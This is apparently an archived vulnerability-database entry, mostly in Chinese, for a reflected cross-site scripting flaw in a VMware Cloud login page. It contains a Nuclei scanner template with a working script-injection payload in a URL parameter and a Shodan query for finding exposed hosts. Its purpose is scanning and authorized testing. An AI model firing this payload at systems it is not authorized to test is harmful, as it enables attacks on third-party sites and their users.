---
title: 'vmware-cloud-xss: VMWare Cloud - Cross Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: vmware
product: VMWare Cloud
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vmware/vmware-cloud-xss.yaml
biupoc_url: https://poc.biu.life/ti/2MoTKdbszX5IFZmogvAZz5tOAjhPQCTzR_V2f0313ehji5bjsAZ7-KfLEWqy3Htf41tv5Lx0s9u9AQ3kdIXnkrbFpUI5TW3OEA
references:
- https://www.scribd.com/document/750003702/nykaa
- https://support.broadcom.com/web/ecx/support-content-notification/-/external/content/SecurityAdvisories/0/25711
- https://www.sentinelone.com/vulnerability-database/cve-2020-3955/
- https://siembiot.eu/cyber-security-news/vmware-nsx-xss-vulnerability-allows-attackers-to-inject-malicious-code/41645
- https://www.linkedin.com/pulse/vmware-nsx-under-attack-xss-flaw-lets-hackers-inject-malicious-sani-wn56c
- https://www.secpod.com/blog/vmware-patches-multiple-vulnerabilities-that-can-potentially-lead-to-privilege-escalation-and-xss-attacks/
- https://gbhackers.com/vmware-nsx-xss-vulnerability/
- https://dbugs.ptsecurity.com/vulnerability/PT-2024-5011
- https://support.broadcom.com/web/ecx/support-content-notification/-/external/content/SecurityAdvisories/0/25738
- https://www.vmware.com/topics/cross-site-scripting
---

# vmware-cloud-xss: VMWare Cloud - Cross Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2MoTKdbszX5IFZmogvAZz5tOAjhPQCTzR_V2f0313ehji5bjsAZ7-KfLEWqy3Htf41tv5Lx0s9u9AQ3kdIXnkrbFpUI5TW3OEA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：VMWare Cloud
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

VMWare Cloud is vulnerable to Reflected Cross Site Scripting vulnerability.

## PoC

```yaml
id: vmware-cloud-xss

info:
  name: VMWare Cloud - Cross Site Scripting
  author: tess
  severity: medium
  description: VMWare Cloud is vulnerable to Reflected Cross Site Scripting vulnerability.
  classification:
    cpe: cpe:2.3:a:vmware:cloud_foundation:*:*:*:*:*:*:*:*
    cwe-id: CWE-80
  metadata:
    verified: true
    max-request: 1
    vendor: vmware
    product: cloud_foundation
    shodan-query: title:"Vmware Cloud"
  tags: vmware,xss,cloud,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/login/?redirectTo=/tenant/e&service=</script><script>alert(document.domain)</script>'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '</script><script>alert(document.domain)</script>'
          - 'let tokens = "'
        condition: and

      - type: word
        part: header
        words:
          - 'text/html'

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100f25baf8d69223f19279a4ba0fee3458b92b26730fdfca75cb5192891b2ee4b57022100f1f9b27c042c48fad1b071c0e2dcae52ff8d8a4b9dfab10ad0556a470707a27e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_vmware-cloud-xss-vmware-cloud-cross-site-scripting.yaml`](../../pocs/2025/2025_vmware-cloud-xss-vmware-cloud-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vmware/vmware-cloud-xss.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://support.broadcom.com/web/ecx/support-content-notification/-/external/content/SecurityAdvisories/0/25711
- https://www.sentinelone.com/vulnerability-database/cve-2020-3955/
- https://siembiot.eu/cyber-security-news/vmware-nsx-xss-vulnerability-allows-attackers-to-inject-malicious-code/41645
- https://www.linkedin.com/pulse/vmware-nsx-under-attack-xss-flaw-lets-hackers-inject-malicious-sani-wn56c
- https://www.secpod.com/blog/vmware-patches-multiple-vulnerabilities-that-can-potentially-lead-to-privilege-escalation-and-xss-attacks/
- https://gbhackers.com/vmware-nsx-xss-vulnerability/
- https://dbugs.ptsecurity.com/vulnerability/PT-2024-5011
- https://support.broadcom.com/web/ecx/support-content-notification/-/external/content/SecurityAdvisories/0/25738
- https://www.vmware.com/topics/cross-site-scripting
